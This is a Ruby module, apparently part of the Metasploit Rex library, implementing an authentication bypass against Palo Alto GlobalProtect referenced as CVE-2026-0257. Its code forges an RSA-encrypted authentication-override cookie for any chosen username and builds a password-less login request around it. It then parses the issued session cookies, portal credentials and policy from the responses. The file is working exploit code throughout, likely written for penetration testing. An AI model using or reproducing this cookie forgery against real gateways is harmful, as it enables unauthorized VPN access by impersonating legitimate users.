# frozen_string_literal: true

require 'base64'
require 'openssl'
require 'rex/text'
require 'uri'

module Rex
  module Proto
    # GlobalProtect's legacy authentication-override cookie and login protocol.
    # See https://github.com/sfewer-r7/CVE-2026-0257 and
    # https://github.com/dlenski/openconnect/blob/master/PAN_GlobalProtect_protocol_doc.md
    module GlobalProtect
      # Encrypt the legacy six-field cookie using the certificate's public key.
      # The vulnerable format uses RSAES-PKCS1-v1_5 without a signature or MAC.
      # @param public_key [OpenSSL::PKey::RSA] Cookie-encryption public key
      # @param username [String] GlobalProtect identity to impersonate
      # @param domain [String] Authentication domain
      # @param client_os [String] Client operating system
      # @param host_id [String] Client host identifier
      # @param timestamp [Integer] Cookie creation time, in Unix seconds
      # @param client_ip [String] Source address recorded in the cookie
      # @return [String] Base64-encoded ciphertext
      # @raise [::ArgumentError] For unsupported keys or unrepresentable fields
      def self.forge_auth_cookie(public_key:, username:, domain: '', client_os: 'Windows', host_id: '', timestamp: Time.now.to_i, client_ip: '0.0.0.0')
        raise ::ArgumentError, 'The cookie certificate must contain an RSA public key' unless public_key.is_a?(OpenSSL::PKey::RSA)
        raise ::ArgumentError, 'The username must not be empty' if username.to_s.empty?
        raise ::ArgumentError, 'The cookie timestamp must be a non-negative integer' unless timestamp.is_a?(Integer) && timestamp >= 0

        fields = [username, domain, client_os, host_id, timestamp, client_ip].map(&:to_s)
        raise ::ArgumentError, 'Cookie fields cannot contain semicolons or NUL bytes' if fields.any? { |field| field.include?(';') || field.include?("\x00") }

        plaintext = fields.join(';')
        # RFC 8017 section 7.2.1 requires at least eleven bytes of padding.
        maximum = ((public_key.n.num_bits + 7) / 8) - 11
        raise ::ArgumentError, "Cookie plaintext is #{plaintext.bytesize} bytes; this RSA key permits #{maximum}" if plaintext.bytesize > maximum

        Rex::Text.encode_base64(public_key.public_encrypt(plaintext, OpenSSL::PKey::RSA::PKCS1_PADDING))
      end

      # Form fields used by the GlobalProtect gateway/portal login endpoint.
      # @param server [String] Listener hostname
      # @param username [String] Requested identity
      # @param cookie [String] Authentication-override cookie, or empty for a control
      # @param context [String] Either gateway or portal
      # @param client_os [String] Client operating system
      # @param host_id [String] Client host identifier
      # @param computer [String] Client computer name, retained for subsequent tunnel requests
      # @return [Hash{String => String}] Form parameters
      def self.login_parameters(server:, username:, cookie:, context:, client_os: 'Windows', host_id: '', computer: '')
        raise ::ArgumentError, 'Login context must be gateway or portal' unless %w[gateway portal].include?(context)

        {
          'prot' => 'https',
          'server' => server,
          'inputStr' => '',
          'jnlpReady' => 'jnlpReady',
          'ok' => 'Login',
          'direct' => 'yes',
          'clientVer' => '4100',
          'user' => username,
          'passwd' => '',
          'context' => context,
          'clientos' => client_os,
          'clientgpversion' => '6.0.0',
          'host-id' => host_id,
          'computer' => computer,
          'portal-userauthcookie' => cookie,
          'portal-prelogonuserauthcookie' => ''
        }
      end

      # Parse issued connection credentials, rejecting error pages and mere echoes.
      # The argument positions are part of the GlobalProtect JNLP wire format.
      # @param document [Nokogiri::XML::Document] Parsed login response
      # @param username [String] Identity that must appear in the issued credentials
      # @return [Hash{Symbol => String}, nil] Connection material, or nil on failure
      def self.parse_login_response(document, username:)
        return unless document&.root&.name == 'jnlp' && document.errors.empty?

        arguments = document.xpath('/jnlp/application-desc/argument').map { |node| URI.decode_www_form_component(node.text) }
        return unless arguments.length >= 8
        return unless arguments[1].match?(/\A[0-9a-f]{32}\z/i)
        return unless arguments[4] == username && !arguments[3].empty? && !arguments[6].empty?
        return if arguments[3] == '(null)' || arguments[6] == '(null)'

        { authcookie: arguments[1], portal: arguments[3], user: arguments[4], domain: arguments[7] }
      rescue ::ArgumentError
        # Invalid percent-encoding is not a valid set of connection credentials.
        nil
      end

      # Parse the authenticated policy returned by the actual portal endpoint,
      # /global-protect/getconfig.esp. Unlike login.esp, this returns a policy,
      # not a gateway JNLP response, and does not echo the username.
      # @param document [Nokogiri::XML::Document] Parsed portal response
      # @param username [String] Identity used for the authenticated request
      # @return [Hash{Symbol => Object}, nil] Portal credentials and policy, or nil
      def self.parse_portal_response(document, username:)
        return unless document&.root&.name == 'policy' && document.errors.empty?

        portal = document.at_xpath('/policy/portal-name')&.text
        role = document.at_xpath('/policy/client-role')&.text
        config_version = document.at_xpath('/policy/portal-config-version')&.text
        digest = document.at_xpath('/policy/config-digest')&.text
        cookie = document.at_xpath('/policy/portal-userauthcookie')&.text
        return if portal.to_s.empty? || role != 'global-protect-full'
        return unless config_version.to_s.match?(/\A\d+\z/) && digest.to_s.match?(/\A[0-9a-f]{32}\z/i)
        return if !cookie.to_s.empty? && Base64.strict_decode64(cookie).bytesize < 128

        {
          user: username, portal: portal, portal_userauthcookie: cookie,
          gateways: document.xpath('/policy/gateways/external/list/entry/@name | /policy/gateways/internal/list/entry/@name').map(&:text),
          policy: document.to_xml
        }
      rescue ::ArgumentError
        nil
      end
    end
  end
end
